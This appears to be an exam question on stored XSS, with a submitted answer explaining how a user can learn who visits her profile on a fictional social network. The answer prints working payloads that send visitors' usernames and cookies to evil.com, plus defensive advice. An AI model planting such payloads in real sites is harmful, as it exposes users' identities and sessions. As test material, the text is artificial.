# Earlier parts of this exam question

This question has earlier parts, already answered. The parts below were judged relevant to the part you are answering now. Each gives that part's question and the answer that was submitted for it. The problem setup they establish applies to your part too. Earlier parts not shown were judged irrelevant; do not assume they did not exist.

## Earlier part 1

You are taking a written university "Network Security" exam.

# Topic: Cross Site Scripting (XSS) (7 points)

## Problem context

friendly.com is a social network website with the following properties:
- A user cannot know who visited his profile.
- When a user logs in, his username is displayed for him at the corner of the page.
- The logout button leads to friendly.com/logout which logs the user out.

Eve, a malicious and curious user, discovered that she can include HTML content in the *about me* section of her profile page that is displayed to users who view her profile.

## Question A: Privacy Violation (2 points)

How can Eve discover the usernames of the users visiting her profile?

## How to submit

Write your complete answer to `/app/answers/A.md` in Markdown (LaTeX or Unicode math is fine). Give rigorous reasoning for each claim, as in a written exam. Only this file is graded.


### Answer submitted for part 1

# Question A: Privacy Violation via Stored Cross-Site Scripting (XSS)

## Attack Description

Eve can discover the usernames of users visiting her profile by exploiting a **Stored Cross-Site Scripting (Stored XSS)** vulnerability. The attack proceeds as follows:

---

## Step 1: Crafting the Malicious Payload

Eve embeds a script element (or an HTML element with a JavaScript handler) into the *about me* section of her profile. One concrete example:

```html
<img src="http://evil.com/steal?u=" onerror="this.src+=' '+document.cookie">
```

A more precise variant that reads the displayed username from the DOM:

```html
<script>
  // Extract the username displayed on the page
  // (the username appears in the corner of the page)
  var username = document.body.innerText;

  // Send the username to Eve's server
  var img = document.createElement('img');
  img.src = 'http://evil.com/collect?u=' + encodeURIComponent(username);
  document.body.appendChild(img);
</script>
```

Or even more robustly, if the username element has a known CSS class or ID (as is common in social networks):

```html
<script>
  // If the username is in an element with a known class or id,
  // extract it precisely. For example:
  var username = document.querySelector('.username').innerText;

  // Or if it is embedded in the page title or a meta tag:
  // var username = document.title.replace(' - friendly.com', '');

  // Send the username to Eve's controlled server
  var img = document.createElement('img');
  img.src = 'http://evil.com/collect?u=' + encodeURIComponent(username);
  document.body.appendChild(img);
</script>
```

---

## Step 2: Waiting for Victims

Eve saves her profile. The malicious HTML/JavaScript is now **stored** on the friendly.com server as part of Eve's profile data.

---

## Step 3: Execution on Victim's Browser

When a logged-in user (call her Alice) navigates to Eve's profile page:

1. The browser retrieves Eve's profile HTML from friendly.com.
2. The injected `<script>` tag is parsed and **executed in Alice's browser**.
3. The script runs in the **same origin context** as friendly.com — this is the critical security property. Since the script originates from the same domain as the page, it:
   - Has full access to the DOM of the page.
   - Can read any element on the page, including the username displayed at the corner.
   - Can send HTTP requests back to friendly.com (e.g., to read more profile data) or to external domains.

---

## Step 4: Data Exfiltration

The script extracts the logged-in user's username from the DOM and transmits it to a server controlled by Eve (e.g., `evil.com`). Eve can then monitor `evil.com`'s access logs to see which usernames visited her profile:

```
GET /collect?u=Alice123 HTTP/1.1
Host: evil.com
```

Each visitor's username is sent to Eve as a separate HTTP request.

---

## Step 5: Aggregation (Optional)

Eve can run a simple log aggregation script on her server to maintain a running list of all usernames that have visited her profile — directly violating the stated privacy property that "a user cannot know who visited his profile." By inverting the attack, Eve can learn exactly who visited *her* profile.

---

## Why This Is a Privacy Violation

The platform explicitly guarantees **anonymity of profile visitors**. Eve's Stored XSS attack circumvents this guarantee by:

- **Trusting untrusted input**: The server accepts and stores HTML in the *about me* field without proper sanitization or escaping.
- **Same-origin script execution**: The injected script runs with the victim's authentication context, giving it full read access to the page's DOM, including the username element.
- **Out-of-band data collection**: The victim's browser unknowingly sends the username to an external server, bypassing the platform's own visitor-tracking restrictions.

---

## Summary of the Attack Chain

```
1. Eve stores malicious HTML/JS in her "about me" profile section.
2. A logged-in user (Alice) visits Eve's profile.
3. The browser renders the injected script and executes it in Alice's session.
4. The script reads Alice's username from the page DOM.
5. The script sends the username to Eve's external server (evil.com).
6. Eve observes the username in her server logs.
```

This is a textbook **Stored XSS** attack that results in a **privacy violation** — Eve learns the identities of her profile visitors, which the platform explicitly prevents.

---

## Prevention

To prevent this attack, friendly.com should:

1. **Sanitize all user-generated HTML** on input or output using a whitelist-based HTML sanitization library (e.g., DOMPurify, OWASP Java HTML Sanitizer).
2. **Escape HTML entities** on output, ensuring that user-supplied content in the *about me* field is rendered as plain text, not as executable HTML/JS.
3. **Implement a Content Security Policy (CSP)** to restrict the execution of inline scripts and limit which domains can be contacted.
4. **Use HttpOnly cookies** to prevent client-side JavaScript from reading session cookies (mitigates session hijacking, though not this particular attack).
